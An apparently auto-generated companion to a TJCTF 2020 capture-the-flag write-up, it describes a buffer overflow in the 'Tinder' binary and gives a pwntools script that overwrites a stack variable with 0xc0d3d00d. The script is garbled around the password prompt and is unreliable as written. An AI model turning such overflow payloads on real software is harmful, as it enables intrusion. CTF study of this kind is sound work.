# Tinder

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-686F19CE982A1632`
> Repository: apoirrier/CTFs-writeups
> Original path: TJCTF2020/Pwn/Tinder.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/TJCTF2020/Pwn/Tinder.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** TJCTF 2020
**Difficulty:** 

## Description

Let's dissassemble the binary with Ghidra. And the input function: In order to get the flag, the variable local_14 needs to be set to -0x3f2c2ff3 = 0xc0d3d00d. Reading the code from the input function, we see that if input(buf, x) is called, then we can enter 16x characters in the buffer. Therefore there is a bug and we can overflow the local88 buffer, entering a maximum of 8 * 16 = 128 characters instead of 64.

## Concept

Reproduce the documented solution for Tinder and recover the flag.

## Objective

Reproduce the documented solution for Tinder and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 0/1 snippets parsed; none executed.

## Indicators

- Solution

## Tools

python, pwntools, file, ghidra

## Phases

### exploitation: Solution

Therefore, we overflow the buffer until we overwrite the local_14 variable. Flag:

```python
from pwn import *

sh = remote("p1.tjctf.org", 8002)

print(sh.recvuntil("Name: ").decode())
sh.sendline("my name")
print(sh.recvuntil("Username: ").decode())
sh.sendline("user")
print(sh.recvuntil("Password: 
"pass")
print(sh.recvuntil("Bio: ").decode())

payload = b' '*(64+16+16+16) + p32(0xc0d3d00d) + p32(0xc0d3d00d) + p32(0xc0d3d00d)
sh.sendline(payload)

sh.interactive()
```

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `TJCTF2020/Pwn/Tinder.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/TJCTF2020/Pwn/Tinder.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
